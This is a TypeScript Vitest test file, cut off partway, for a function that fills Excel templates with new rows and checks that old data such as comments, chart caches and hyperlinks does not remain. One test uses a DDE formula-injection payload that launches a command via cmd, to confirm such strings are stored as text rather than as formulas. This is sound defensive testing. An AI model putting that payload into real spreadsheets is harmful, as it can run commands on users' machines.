import { describe, expect, it } from 'vitest'
import { OUTPUT_XLSX_CELL_MAX_CHARS, OUTPUT_XLSX_MAX_COLUMNS, OUTPUT_XLSX_MAX_ROWS, OUTPUT_XLSX_MAX_SHEETS, type OutputWorkbookInput } from '@shared/types'
import { EditRefusal } from './editCommon'
import { loadXlsxWorkbook } from './preview'
import { SHEET_DATA, SHEET_SCRATCH, SHEET_SUMMARY, TABLE, WORKBOOK, changedParts, fixtureParts, makeBook, miniBook, partsOf, textOf, vmlNotes } from './xlsxTestBook'
import { riskyFormulaCall, xlsxFromTemplate } from './xlsxTemplate'

const SHEET_XML = 'xl/worksheets/sheet1.xml'
const sorted = (l: string[]): string[] => [...l].sort()

async function open(buf: Buffer): Promise<import('exceljs').Workbook> {
  const r = await loadXlsxWorkbook(buf)
  if ('problem' in r) throw new Error(r.problem)
  return r.wb
}

async function refusal(template: Buffer, wb: unknown): Promise<EditRefusal> {
  try {
    await xlsxFromTemplate(template, wb as OutputWorkbookInput)
  } catch (e) {
    if (e instanceof EditRefusal) return e
    throw e
  }
  throw new Error('expected a refusal')
}

function cellXml(xml: string, ref: string): string {
  const m = new RegExp(`<c r="${ref}"(?:[^>]*/>|[^>]*>.*?</c>)`).exec(xml)
  return m ? m[0] : ''
}

const TABLE_PLAIN = TABLE.replace(/<calculatedColumnFormula>.*?<\/calculatedColumnFormula>/, '').replace('<tableColumn id="4" name="Total"></tableColumn>', '<tableColumn id="4" name="Total"/>')

const fiveRows = [
  ['bolt', 3, 0.15, 0.45],
  ['nut', 5, 0.2, 1],
  ['screw', 7, 0.1, 0.7],
  ['washer', 11, 0.05, 0.55],
  ['clip', 13, 0.01, 0.13]
]

describe('xlsxFromTemplate: filling a template sheet', () => {
  it('writes the rows under the template header with the template styles, resizes its table and keeps everything else', async () => {
    const template = await makeBook()
    const before = Buffer.from(template)
    const r = await xlsxFromTemplate(template, { sheets: [{ name: 'Data', columns: [{ header: 'Name' }, { header: 'Qty' }, { header: 'Price' }, { header: 'Total' }], rows: fiveRows }] })
    // the template buffer is not changed
    expect(template.equals(before)).toBe(true)
    const xml = await textOf(r.buffer, SHEET_XML)
    // header cells keep their style, data cells take the style of the template's first data row (B and C by column, D)
    expect(cellXml(xml, 'A1')).toBe('<c r="A1" s="1" t="inlineStr"><is><t>Name</t></is></c>')
    expect(cellXml(xml, 'B1')).toContain('s="1"')
    expect(cellXml(xml, 'A6')).toBe('<c r="A6" t="inlineStr"><is><t>clip</t></is></c>')
    expect(cellXml(xml, 'B6')).toBe('<c r="B6" s="2"><v>13</v></c>')
    expect(cellXml(xml, 'C4')).toBe('<c r="C4" s="3"><v>0.1</v></c>')
    expect(cellXml(xml, 'D3')).toBe('<c r="D3" s="2"><v>1</v></c>')
    // the template formulas in the data area were replaced by the values
    expect(xml).not.toMatch(/<f>/)
    // a table whose header row is the header row now covers the new data
    const table = await textOf(r.buffer, 'xl/tables/table1.xml')
    expect(table).toContain('ref="A1:D6"')
    expect(table).toContain('<autoFilter ref="A1:D6"/>')
    expect(table).toContain('<calculatedColumnFormula>')
    // outside the data columns: the merged note and its merge, the frozen pane, validations, widths
    expect(xml).toContain('<c r="F1" s="4" t="s"><v>6</v></c>')
    expect(xml).toContain('<mergeCells count="1"><mergeCell ref="F1:G2"/></mergeCells>')
    expect(xml).toContain('<pane ySplit="1" topLeftCell="A2" activePane="bottomLeft" state="frozen"/>')
    expect(xml).toContain('<cols><col min="1" max="1" width="20.7109375" customWidth="1"/><col min="2" max="3" width="12.7109375" style="2" customWidth="1"/></cols>')
    expect(xml).toContain('<dimension ref="A1:G6"/>')
    // the other sheets, styles, charts, drawings and docProps are the template's own bytes; the comment on the old data (B2) and
    // its note shape went, and the shared strings of the cleared cells were blanked
    expect(await changedParts(template, r.buffer)).toEqual(
      sorted([
        '[Content_Types].xml',
        'xl/_rels/workbook.xml.rels',
        'xl/calcChain.xml',
        'xl/comments1.xml',
        'xl/drawings/vmlDrawing1.vml',
        'xl/sharedStrings.xml',
        SHEET_XML,
        'xl/worksheets/_rels/sheet1.xml.rels',
        'xl/tables/table1.xml',
        'xl/workbook.xml'
      ])
    )
    const wb = await open(r.buffer)
    const ws = wb.getWorksheet('Data')!
    expect(ws.getCell('A6').value).toBe('clip')
    expect(ws.getCell('B6').value).toBe(13)
    expect(ws.getCell('A1').font?.bold).toBe(true)
    expect(ws.getCell('B2').numFmt).toBe('#,##0.00')
    expect(wb.worksheets.map((w) => w.name)).toEqual(['Data', 'Summary', 'Scratch'])
  })

  it('says what was kept and what was cleared', async () => {
    const r = await xlsxFromTemplate(await makeBook(), { sheets: [{ name: 'data', columns: [{ header: 'Name' }, { header: 'Qty' }], rows: [['only', 1]] }] })
    const notes = r.notes.join('\n')
    expect(notes).toMatch(/Kept from the template: its theme, cell styles, column widths and defined names, the other template sheets \("Summary", "Scratch"\) untouched, charts, tables/)
    expect(notes).toMatch(/Filled the template sheet "Data": header row 1, 1 data row from row 2, starting at column A/)
    expect(notes).toMatch(/table "Table1" now covers A1:D2 \(it was A1:D3\)/)
    expect(notes).toMatch(/Cleared \d+ old values and 2 formulas/)
    expect(notes).toMatch(/formulas in the data area are cleared, not moved/)
    expect(notes).toMatch(/On "Data" the template's conditional formats keep their old cell ranges/)
    expect(notes).toMatch(/On "Data" the template's data validations keep their old cell ranges/)
    expect(notes).toMatch(/Excel recalculates all formulas/)
    // the old row 3 is empty but still styled, and the old formulas in the data area are gone
    const xml = await textOf(r.buffer, SHEET_XML)
    expect(cellXml(xml, 'B3')).toBe('<c r="B3" s="2"/>')
    expect(cellXml(xml, 'D2')).toBe('<c r="D2" s="2"/>')
    expect(cellXml(xml, 'A3')).toBe('') // a cleared cell with no style goes away
    expect((await textOf(r.buffer, 'xl/tables/table1.xml'))).toContain('ref="A1:D2"')
  })

  it('applies a number format per column to numbers and a width per column, like the edit operations', async () => {
    const template = await makeBook()
    const r = await xlsxFromTemplate(template, {
      sheets: [{ name: 'Data', columns: [{ header: 'Name', width: 40 }, { header: 'Qty' }, { header: 'Price', width: 300 }], rows: [['bolt', 1234, 0.5, 'x']], numberFormat: [null, '#,##0', '0.0%', '0.000'] }]
    })
    const xml = await textOf(r.buffer, SHEET_XML)
    const styles = await textOf(r.buffer, 'xl/styles.xml')
    expect(cellXml(xml, 'B2')).toBe('<c r="B2" s="5"><v>1234</v></c>')
    expect(cellXml(xml, 'C2')).toBe('<c r="C2" s="3"><v>0.5</v></c>') // already 0.0%
    expect(cellXml(xml, 'D2')).toContain('t="inlineStr"') // text: no number format
    expect(styles).toContain('<xf numFmtId="3" fontId="0" fillId="0" borderId="0" xfId="0" applyNumberFormat="1"/></cellXfs>')
    expect(xml).toContain('<col min="1" max="1" width="40" customWidth="1"/>')
    expect(xml).toContain('<col min="3" max="3" width="255" style="2" customWidth="1"/>')
    const ws = (await open(r.buffer)).getWorksheet('Data')!
    expect(ws.getCell('B2').numFmt).toBe('#,##0')
    expect(ws.getColumn(1).width).toBe(40)
  })

  it('renames the columns of a table without calculated columns together with its header cells', async () => {
    const template = await makeBook({ 'xl/tables/table1.xml': TABLE_PLAIN })
    const r = await xlsxFromTemplate(template, { sheets: [{ name: 'Data', columns: [{ header: 'Item' }, { header: 'Count' }], rows: [['bolt', 1]] }] })
    const table = await textOf(r.buffer, 'xl/tables/table1.xml')
    expect(table).toContain('<tableColumn id="1" name="Item"/><tableColumn id="2" name="Count"/><tableColumn id="3" name="Price"/>')
    expect(table).toContain('ref="A1:D2"')
    expect(r.notes.join(' ')).toMatch(/has the new column names/)
    const ws = (await open(r.buffer)).getWorksheet('Data')!
    expect(ws.getCell('A1').value).toBe('Item')
    expect(ws.getCell('B1').value).toBe('Count')
  })

  it('refuses to rename the columns of a table that has calculated columns, repeated names, or a totals row', async () => {
    const template = await makeBook()
    const e = await refusal(template, { sheets: [{ name: 'Data', columns: [{ header: 'Item' }], rows: [['a']] }] })
    expect(e.message).toMatch(/calculated columns/)
    const plain = await makeBook({ 'xl/tables/table1.xml': TABLE_PLAIN })
    expect((await refusal(plain, { sheets: [{ name: 'Data', columns: [{ header: 'Qty' }, { header: 'Qty' }], rows: [] }] })).message).toMatch(/unique/)
    const totals = await makeBook({ 'xl/tables/table1.xml': TABLE_PLAIN.replace('totalsRowShown="0"', 'totalsRowCount="1"') })
    expect((await refusal(totals, { sheets: [{ name: 'Data', rows: [['a']] }] })).message).toMatch(/totals row/)
  })

  it('keeps the header and one empty data row in a table when there are no rows, and lets the header stay when "columns" is left out', async () => {
    const r = await xlsxFromTemplate(await makeBook(), { sheets: [{ name: 'Data', rows: [] }] })
    expect(await textOf(r.buffer, 'xl/tables/table1.xml')).toContain('ref="A1:D2"')
    const xml = await textOf(r.buffer, SHEET_XML)
    expect(cellXml(xml, 'A1')).toBe('<c r="A1" s="1" t="s"><v>0</v></c>') // untouched template header
    expect(cellXml(xml, 'A2')).toBe('') // the old "bolt" is gone
    expect(cellXml(xml, 'B2')).toBe('<c r="B2" s="2"/>')
  })

  it('finds the header row and column in the template instead of assuming A1', async () => {
    const rows =
      '<row r="2"><c r="B2" s="1" t="inlineStr"><is><t>Item</t></is></c><c r="C2" s="1" t="inlineStr"><is><t>Cost</t></is></c></row>' +
      '<row r="3"><c r="B3"><v>1</v></c><c r="C3" s="2"><v>2</v></c></row><row r="4"><c r="B4"><v>3</v></c><c r="C4" s="2"><v>4</v></c></row><row r="5"><c r="B5"><v>9</v></c><c r="H5"><v>88</v></c></row>'
    const r = await xlsxFromTemplate(await miniBook(rows), { sheets: [{ name: 'S', columns: [{ header: 'Thing' }, { header: 'Price' }, { header: 'Extra' }], rows: [['a', 1.5, true]] }] })
    // the first row with a value is row 2, so the header is B2 and the data starts at B3
    const xml = await textOf(r.buffer, SHEET_XML)
    expect(cellXml(xml, 'B2')).toBe('<c r="B2" s="1" t="inlineStr"><is><t>Thing</t></is></c>')
    expect(cellXml(xml, 'C2')).toContain('<t>Price</t>')
    expect(cellXml(xml, 'D2')).toBe('<c r="D2" s="1" t="inlineStr"><is><t>Extra</t></is></c>')
    expect(cellXml(xml, 'B3')).toContain('<t>a</t>')
    expect(cellXml(xml, 'C3')).toBe('<c r="C3" s="2"><v>1.5</v></c>')
    expect(cellXml(xml, 'D3')).toContain('t="b"')
    expect(r.notes.join(' ')).toMatch(/header row 2, 1 data row from row 3, starting at column B/)
    // the old rows below are cleared in the data columns only; H5 is outside and stays
    expect(cellXml(xml, 'B4')).toBe('')
    expect(cellXml(xml, 'C4')).toBe('<c r="C4" s="2"/>')
    expect(cellXml(xml, 'B5')).toBe('')
    expect(cellXml(xml, 'H5')).toBe('<c r="H5"><v>88</v></c>')
    // an empty template sheet: header at row 1, column A
    const empty = await xlsxFromTemplate(await miniBook(''), { sheets: [{ name: 'S', columns: [{ header: 'A' }], rows: [[1]] }] })
    expect(cellXml(await textOf(empty.buffer, SHEET_XML), 'A2')).toBe('<c r="A2"><v>1</v></c>')
  })

  it('takes a style from the first data row only where the template has one', async () => {
    const rows =
      '<row r="1"><c r="A1" s="1" t="inlineStr"><is><t>H1</t></is></c><c r="B1" s="1" t="inlineStr"><is><t>H2</t></is></c></row><row r="2"><c r="A2" s="4"><v>1</v></c></row><row r="3"><c r="A3" s="3"><v>1</v></c><c r="B3" s="3"><v>1</v></c></row>'
    const r = await xlsxFromTemplate(await miniBook(rows), { sheets: [{ name: 'S', columns: [{ header: 'a' }, { header: 'b' }, { header: 'c' }], rows: [[1, 2, 3], [4, 5, 6]] }] })
    const xml = await textOf(r.buffer, SHEET_XML)
    expect(cellXml(xml, 'A2')).toBe('<c r="A2" s="4"><v>1</v></c>')
    expect(cellXml(xml, 'A3')).toBe('<c r="A3" s="4"><v>4</v></c>') // row 3 had s=3; the first data row wins
    // no cell for B in the first data row: B keeps what the cell has (B3 was s=3)
    expect(cellXml(xml, 'B3')).toBe('<c r="B3" s="3"><v>5</v></c>')
    expect(cellXml(xml, 'B2')).toBe('<c r="B2"><v>2</v></c>')
    // a header cell past the template's takes the style of the one to its left
    expect(cellXml(xml, 'C1')).toContain('s="1"')
  })
})

describe('xlsxFromTemplate: other sheets', () => {
  it('adds a sheet the template does not have after its sheets, with the first sheet header style and widths', async () => {
    const template = await makeBook()
    const r = await xlsxFromTemplate(template, {
      sheets: [
        { name: 'Extra: 1', columns: [{ header: 'A' }, { header: 'B', width: 7 }, { header: 'C' }], rows: [['x', 1, 2], ['y']], numberFormat: [null, '0.0'] },
        { name: 'Data', columns: [{ header: 'Name' }], rows: [['z']] }
      ]
    })
    const wb = await open(r.buffer)
    expect(wb.worksheets.map((w) => w.name)).toEqual(['Data', 'Summary', 'Scratch', 'Extra- 1'])
    const xml = await textOf(r.buffer, 'xl/worksheets/sheet4.xml')
    // header style 1 from the template's header row, then the last one repeats; widths: the template's, or the given one
    expect(cellXml(xml, 'A1')).toBe('<c r="A1" s="1" t="inlineStr"><is><t>A</t></is></c>')
    expect(cellXml(xml, 'C1')).toContain('s="1"')
    expect(xml).toContain('<col min="1" max="1" width="20.7109375" customWidth="1"/><col min="2" max="2" width="7" customWidth="1"/>')
    expect(cellXml(xml, 'B2')).toMatch(/^<c r="B2" s="\d+"><v>1<\/v><\/c>$/)
    expect(cellXml(xml, 'A3')).toContain('<t>y</t>')
    expect(r.notes.join(' ')).toMatch(/Added the sheet "Extra- 1" \(not in the template\) after the template's sheets, with the template header style/)
    // the template's other sheets stay the template's bytes
    const a = await partsOf(template)
    const b = await partsOf(r.buffer)
    expect(b.get('xl/worksheets/sheet2.xml')!.equals(a.get('xl/worksheets/sheet2.xml')!)).toBe(true)
    expect(b.get('xl/worksheets/sheet3.xml')!.equals(a.get('xl/worksheets/sheet3.xml')!)).toBe(true)
  })

  it('adds a sheet without a header style when the template has none, and plain rows', async () => {
    const r = await xlsxFromTemplate(await miniBook('<row r="1"><c r="A1" t="inlineStr"><is><t>H</t></is></c></row>'), { sheets: [{ name: 'More', rows: [[1, 'two']] }] })
    const xml = await textOf(r.buffer, 'xl/worksheets/sheet2.xml')
    expect(cellXml(xml, 'A1')).toBe('<c r="A1"><v>1</v></c>')
    expect(r.notes.join(' ')).toMatch(/Added the sheet "More" \(not in the template\) after the template's sheets\./)
  })

  it('never writes a string as a formula', async () => {
    const r = await xlsxFromTemplate(await makeBook(), { sheets: [{ name: 'Data', rows: [['=cmd|\' /c calc\'!A1', '=1+1']] }, { name: 'New', rows: [['=SUM(A1)']] }] })
    for (const part of [SHEET_XML, 'xl/worksheets/sheet4.xml']) {
      const x = await textOf(r.buffer, part)
      expect(x).not.toMatch(/<f[ >]/)
    }
    const wb = await open(r.buffer)
    expect(wb.getWorksheet('Data')!.getCell('A2').value).toBe("=cmd|' /c calc'!A1")
    expect(wb.getWorksheet('New')!.getCell('A1').value).toBe('=SUM(A1)')
  })
})

describe('xlsxFromTemplate: what it refuses', () => {
  it('a protected template sheet, a chart sheet, a merged or dynamic-array cell in the data area', async () => {
    const prot = await miniBook('<row r="1"><c r="A1" t="inlineStr"><is><t>H</t></is></c></row>', '<sheetProtection sheet="1"/>')
    expect((await refusal(prot, { sheets: [{ name: 'S', rows: [[1]] }] })).message).toMatch(/protected in Excel/)
    const merged = await miniBook('<row r="1"><c r="A1" t="inlineStr"><is><t>H</t></is></c></row><row r="2"><c r="A2"/></row>', '<mergeCells count="1"><mergeCell ref="A2:B2"/></mergeCells>')
    expect((await refusal(merged, { sheets: [{ name: 'S', rows: [[1, 2]] }] })).message).toMatch(/merged cell at B2/)
    const dyn = await miniBook('<row r="1"><c r="A1" t="inlineStr"><is><t>H</t></is></c></row><row r="2"><c r="A2" cm="1"><v>1</v></c></row>')
    expect((await refusal(dyn, { sheets: [{ name: 'S', rows: [[1]] }] })).message).toMatch(/dynamic-array or rich-value cell at A2/)
    const wb = WORKBOOK.replace('</sheets>', '<sheet name="Chart" sheetId="9" r:id="rId9"/></sheets>')
    const rels = (await textOf(await makeBook(), 'xl/_rels/workbook.xml.rels')).replace('</Relationships>', '<Relationship Id="rId9" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/chartsheet" Target="chartsheets/sheet1.xml"/></Relationships>')
    const cs = await makeBook({ 'xl/workbook.xml': wb, 'xl/_rels/workbook.xml.rels': rels, 'xl/chartsheets/sheet1.xml': '<chartsheet xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main"/>' })
    expect((await refusal(cs, { sheets: [{ name: 'Chart', rows: [[1]] }] })).message).toMatch(/chart sheet/)
  })

  const SHARED_IN =
    '<row r="1"><c r="A1" t="inlineStr"><is><t>H</t></is></c><c r="B1" t="inlineStr"><is><t>G</t></is></c></row><row r="2"><c r="A2"><v>1</v></c><c r="B2"><f t="shared" ref="B2:B3" si="0">A2*2</f><v>2</v></c></row><row r="3"><c r="A3"><v>2</v></c><c r="B3"><f t="shared" si="0"/><v>4</v></c></row>'

  it('clears a shared formula that lies wholly inside the data area, and refuses one that reaches outside it', async () => {
    const r = await xlsxFromTemplate(await miniBook(SHARED_IN), { sheets: [{ name: 'S', columns: [{ header: 'H' }, { header: 'G' }], rows: [[1, 2]] }] })
    const xml = await textOf(r.buffer, SHEET_XML)
    expect(xml).not.toMatch(/<f[ >]/)
    expect(cellXml(xml, 'B2')).toBe('<c r="B2"><v>2</v></c>')
    expect(cellXml(xml, 'B3')).toBe('')
    // the same formula spread across a column the new data does not cover
    const wide = SHARED_IN.replace('ref="B2:B3"', 'ref="B2:E3"')
    const e = await refusal(await miniBook(wide), { sheets: [{ name: 'S', columns: [{ header: 'H' }], rows: [[1]] }] })
    expect(e.message).toMatch(/reaches outside its data area \(B2:E3\)/)
  })
})

describe('xlsxFromTemplate: input rules', () => {
  const ok = [{ name: 'Data', rows: [[1]] }]

  it('applies produce_output caps and shapes', async () => {
    const t = await makeBook()
    const bad = async (wb: unknown, re: RegExp): Promise<void> => expect((await refusal(t, wb)).message).toMatch(re)
    await bad(null, /object with a "sheets" list/)
    await bad({ sheets: [] }, /at least one sheet/)
    await bad({ sheets: Array.from({ length: OUTPUT_XLSX_MAX_SHEETS + 1 }, (_, i) => ({ name: `S${i}`, rows: [] })) }, /at most 20 sheets/)
    await bad({ sheets: [{ rows: [] }] }, /needs a name/)
    await bad({ sheets: [{ name: 'a' }] }, /needs a "rows" list/)
    await bad({ sheets: [{ name: 'a', rows: Array.from({ length: OUTPUT_XLSX_MAX_ROWS + 1 }, () => []) }] }, /more than 10000 rows/)
    await bad({ sheets: [{ name: 'a', rows: ['x'] }] }, /row 1 is not a list/)
    await bad({ sheets: [{ name: 'a', rows: [Array.from({ length: OUTPUT_XLSX_MAX_COLUMNS + 1 }, () => 1)] }] }, /more than 256 columns/)
    await bad({ sheets: [{ name: 'a', rows: [[Number.NaN]] }] }, /not a finite number/)
    await bad({ sheets: [{ name: 'a', rows: [['x'.repeat(OUTPUT_XLSX_CELL_MAX_CHARS + 1)]] }] }, /longer than/)
    await bad({ sheets: [{ name: 'a', rows: [[{ formula: 'A1' }]] }] }, /must be text, a number/)
    await bad({ sheets: [{ name: 'a', rows: [], columns: 'x' }] }, /"columns" must be a list/)
    await bad({ sheets: [{ name: 'a', rows: [], columns: [{ header: 5 }] }] }, /headers must be text/)
    await bad({ sheets: [{ name: 'a', rows: [], columns: [{ header: 'a', width: Number.NaN }] }] }, /widths must be numbers/)
    await bad({ sheets: [{ name: 'a', rows: [], numberFormat: ['0\u0001'] }] }, /hidden character/)
    await bad({ sheets: [{ name: 'a', rows: [], numberFormat: ['0"x'] }] }, /unbalanced/)
    await bad({ sheets: [{ name: 'a', rows: [], numberFormat: ['x'.repeat(65)] }] }, /at most 64 characters/)
    expect((await xlsxFromTemplate(t, { sheets: ok })).buffer.length).toBeGreaterThan(0)
  })

  it('refuses a package it cannot open', async () => {
    expect((await refusal(Buffer.from('nope'), { sheets: ok })).message).toMatch(/could not open the template/)
  })

  it('removes characters XML cannot hold from text and says so', async () => {
    const r = await xlsxFromTemplate(await makeBook(), { sheets: [{ name: 'Data', columns: [{ header: 'Na\u0001me' }], rows: [['a\u0000b']] }] })
    expect(r.notes.join(' ')).toMatch(/2 characters that XML cannot hold/)
  })

  it('sanitizes the sheet names the way produce_output does', async () => {
    const r = await xlsxFromTemplate(await makeBook(), { sheets: [{ name: 'History', rows: [[1]] }, { name: 'a/b', rows: [[2]] }] })
    expect((await open(r.buffer)).worksheets.map((w) => w.name)).toEqual(['Data', 'Summary', 'Scratch', 'History-', 'a-b'])
  })
})

describe('xlsxFromTemplate: exceljs-sized sanity', () => {
  it('a sheet filled with the template SHEET_DATA constant reads back through the preview path', async () => {
    expect(SHEET_DATA.length).toBeGreaterThan(100)
    const rows = Array.from({ length: 200 }, (_, i) => [`item ${i}`, i, i / 10, i * 2])
    const r = await xlsxFromTemplate(await makeBook(), { sheets: [{ name: 'Data', columns: [{ header: 'Name' }, { header: 'Qty' }, { header: 'Price' }, { header: 'Total' }], rows }] })
    const ws = (await open(r.buffer)).getWorksheet('Data')!
    expect(ws.getCell('A201').value).toBe('item 199')
    expect(ws.getCell('D201').value).toBe(398)
    expect(await textOf(r.buffer, 'xl/tables/table1.xml')).toContain('ref="A1:D201"')
  })
})

// ---------- security review M1: old data must not travel with the result ----------

const REL_T = 'http://schemas.openxmlformats.org/officeDocument/2006/relationships/'
const NS_MAIN = 'http://schemas.openxmlformats.org/spreadsheetml/2006/main'
const HEAD = '<?xml version="1.0" encoding="UTF-8" standalone="yes"?>\n'

const fx = (name: string): string => fixtureParts()[name] as string

const SECRET_COMMENTS = `${HEAD}<comments xmlns="${NS_MAIN}"><authors><author>Pat</author></authors><commentList><comment ref="B2" authorId="0"><text><r><t>check this</t></r></text></comment><comment ref="A4" authorId="0"><text><r><t>SECRET_COMMENT</t></r></text></comment><comment ref="F1" authorId="0"><text><r><t>keep this note</t></r></text></comment></commentList></comments>`

const SECRET_CHART = fx('xl/charts/chart1.xml')
  .replace('<c:f>Data!$B$1</c:f>', '<c:f>Data!$B$1</c:f><c:strCache><c:ptCount val="1"/><c:pt idx="0"><c:v>SECRET_TITLE</c:v></c:pt></c:strCache>')
  .replace('<c:f>Data!$A$2:$A$3</c:f>', '<c:f>Data!$A$2:$A$3</c:f><c:strCache><c:ptCount val="2"/><c:pt idx="0"><c:v>SECRET_CAT</c:v></c:pt><c:pt idx="1"><c:v>SECRET_CAT2</c:v></c:pt></c:strCache>')
  .replace('<c:f>Data!$B$2:$B$3</c:f>', '<c:f>Data!$B$2:$B$3</c:f><c:numCache><c:formatCode>General</c:formatCode><c:ptCount val="2"/><c:pt idx="0"><c:v>7777771</c:v></c:pt></c:numCache>')

const OTHER_CHART = fx('xl/charts/chart1.xml')
  .replace(/Data!/g, 'Summary!')
  .replace('<c:f>Summary!$B$2:$B$3</c:f>', '<c:f>Summary!$B$2:$B$3</c:f><c:numCache><c:ptCount val="1"/><c:pt idx="0"><c:v>OTHER_CACHE</c:v></c:pt></c:numCache>')

/** The fixture with old data hidden in every place a cleared cell leaves a copy. */
async function leakyBook(over: Record<string, string | Buffer | null> = {}): Promise<Buffer> {
  const sheet1 = fx('xl/worksheets/sheet1.xml')
    .replace('</sheetData>', '<row r="4"><c r="A4" t="s"><v>7</v></c><c r="B4" t="inlineStr"><is><t>SECRET_INLINE</t></is></c></row></sheetData>')
    .replace('<pageMargins', '<hyperlinks><hyperlink ref="A4" r:id="rId9" display="SECRET_DISPLAY"/><hyperlink ref="F1" r:id="rId10"/></hyperlinks><pageMargins')
  const rels1 = fx('xl/worksheets/_rels/sheet1.xml.rels').replace(
    '</Relationships>',
    `<Relationship Id="rId9" Type="${REL_T}hyperlink" Target="https://old.example/SECRET_URL" TargetMode="External"/><Relationship Id="rId10" Type="${REL_T}hyperlink" Target="https://keep.example/f1" TargetMode="External"/></Relationships>`
  )
  return makeBook({
    'xl/worksheets/sheet1.xml': sheet1,
    'xl/worksheets/_rels/sheet1.xml.rels': rels1,
    'xl/sharedStrings.xml': fx('xl/sharedStrings.xml').replace('</sst>', '<si><t>SECRET_SST</t></si></sst>').replace('uniqueCount="7"', 'uniqueCount="8"'),
    'xl/comments1.xml': SECRET_COMMENTS,
    'xl/drawings/vmlDrawing1.vml': vmlNotes('s1', [[1, 1], [3, 0], [0, 5]]),
    'xl/charts/chart1.xml': SECRET_CHART,
    'xl/charts/chart2.xml': OTHER_CHART,
    ...over
  })
}

const FILL = { sheets: [{ name: 'Data', columns: [{ header: 'Name' }, { header: 'Qty' }, { header: 'Price' }, { header: 'Total' }], rows: [['new', 1, 2, 3]] }] }

async function allText(buf: Buffer): Promise<Map<string, string>> {
  const out = new Map<string, string>()
  for (const [name, bytes] of await partsOf(buf)) out.set(name, bytes.toString('utf8'))
  return out
}

describe('xlsxFromTemplate: no old data stays behind (M1)', () => {
  it('leaves no string of the cleared area in any part: shared strings, chart caches, comments, hyperlinks', async () => {
    const template = await leakyBook()
    // the leak is really there before
    const before = [...(await allText(template)).values()].join('\n')
    for (const s of ['SECRET_SST', 'SECRET_INLINE', 'SECRET_COMMENT', 'SECRET_URL', 'SECRET_DISPLAY', 'SECRET_CAT', 'SECRET_TITLE', '7777771']) expect(before, s).toContain(s)
    const r = await xlsxFromTemplate(template, FILL)
    const parts = await allText(r.buffer)
    for (const [name, text] of parts) {
      for (const s of ['SECRET', '7777771']) expect(text.includes(s), `${name} holds ${s}`).toBe(false)
    }
    expect(parts.get('xl/comments1.xml')).not.toContain('check this') // (the other sheet's own note, comments2.xml, is not touched)
    // the old rows' text from the shared string table (the template's own validation list "bolt,nut,screw" is a rule, not data)
    expect(parts.get('xl/sharedStrings.xml')).not.toMatch(/bolt|nut/)
    // what is not old data stays: the merged note (still used), the comment and link outside the data area
    expect(parts.get('xl/sharedStrings.xml')).toContain('Merged note')
    expect(parts.get('xl/comments1.xml')).toContain('keep this note')
    expect(parts.get('xl/comments1.xml')).not.toContain('ref="A4"')
    expect(parts.get('xl/comments1.xml')).not.toContain('ref="B2"')
    expect(parts.get('xl/worksheets/_rels/sheet1.xml.rels')).toContain('https://keep.example/f1')
    expect(parts.get('xl/worksheets/_rels/sheet1.xml.rels')).not.toContain('rId9')
    expect(parts.get(SHEET_XML)).toContain('<hyperlinks><hyperlink ref="F1" r:id="rId10"/></hyperlinks>')
    expect(parts.get(SHEET_XML)).toContain('<legacyDrawing r:id="rId2"/>') // the note shape of F1 is still there
    const vml = parts.get('xl/drawings/vmlDrawing1.vml') as string
    expect((vml.match(/<v:shape\s/g) ?? []).length).toBe(1)
    expect(vml).toContain('<x:Row>0</x:Row><x:Column>5</x:Column>')
    // indexes stay: the blanked entries keep their place
    expect((parts.get('xl/sharedStrings.xml') as string).match(/<si>/g)?.length).toBe(8)
    expect(parts.get('xl/sharedStrings.xml')).toContain('<si><t/></si>')
    // a chart that reads a filled sheet lost its stored values (and nothing else); one that reads another sheet kept them
    expect(parts.get('xl/charts/chart1.xml')).not.toMatch(/Cache/)
    expect(parts.get('xl/charts/chart1.xml')).toContain('<c:f>Data!$B$2:$B$3</c:f></c:numRef>')
    expect(parts.get('xl/charts/chart2.xml')).toBe(OTHER_CHART)
    // the notes say what was done and what stays
    const notes = r.notes.join('\n')
    expect(notes).toMatch(/Removed 2 comments from the data area of "Data"/)
    expect(notes).toMatch(/Removed 1 hyperlink from the data area of "Data"/)
    expect(notes).toMatch(/Blanked \d+ shared strings? that no cell uses any more/)
    expect(notes).toMatch(/1 chart that reads a filled sheet lost the values stored in it/)
    expect(notes).toMatch(/Old content that stays: the other template sheets, the formulas and stored results on them, the defined names, conditional formats, data validations and filter values/)
    // an Excel-compatible reader still opens it
    const ws = (await open(r.buffer)).getWorksheet('Data')!
    expect(ws.getCell('A2').value).toBe('new')
  })

  it('drops a comments part, its note drawing and the legacy drawing element when every comment was in the data area', async () => {
    const template = await makeBook()
    const r = await xlsxFromTemplate(template, FILL)
    const names = [...(await partsOf(r.buffer)).keys()]
    for (const gone of ['xl/comments1.xml', 'xl/drawings/vmlDrawing1.vml']) expect(names).not.toContain(gone)
    expect(await textOf(r.buffer, 'xl/worksheets/_rels/sheet1.xml.rels')).not.toMatch(/comments1|vmlDrawing1/)
    expect(await textOf(r.buffer, SHEET_XML)).not.toContain('legacyDrawing')
    expect(await textOf(r.buffer, '[Content_Types].xml')).not.toContain('comments1.xml')
    // the other sheets' comments are untouched
    expect(names).toContain('xl/comments2.xml')
    expect(names).toContain('xl/drawings/vmlDrawing2.vml')
    expect((await partsOf(r.buffer)).get('xl/comments2.xml')!.equals((await partsOf(template)).get('xl/comments2.xml')!)).toBe(true)
    expect(r.notes.join('\n')).toMatch(/Removed 1 comment from the data area of "Data"/)
  })

  it('empties the text of a comment whose note shape it cannot find exactly, and says so', async () => {
    const r = await xlsxFromTemplate(await makeBook({ 'xl/drawings/vmlDrawing1.vml': '<xml xmlns:v="urn:schemas-microsoft-com:vml"><v:shape id="s1"/></xml>' }), FILL)
    const comments = await textOf(r.buffer, 'xl/comments1.xml')
    expect(comments).not.toContain('check this')
    expect(comments).toContain('<comment ref="B2" authorId="0"><text><t/></text></comment>')
    expect(r.notes.join('\n')).toMatch(/1 comment in the data area of "Data" could not be removed exactly and was emptied of text/)
  })

  it('refuses a threaded comment in the data area, and a pivot cache built on a filled sheet', async () => {
    const rels = fx('xl/worksheets/_rels/sheet1.xml.rels').replace('</Relationships>', `<Relationship Id="rId11" Type="http://schemas.microsoft.com/office/2017/10/relationships/threadedComment" Target="../threadedComments/threadedComment1.xml"/></Relationships>`)
    const threaded = await makeBook({
      'xl/worksheets/_rels/sheet1.xml.rels': rels,
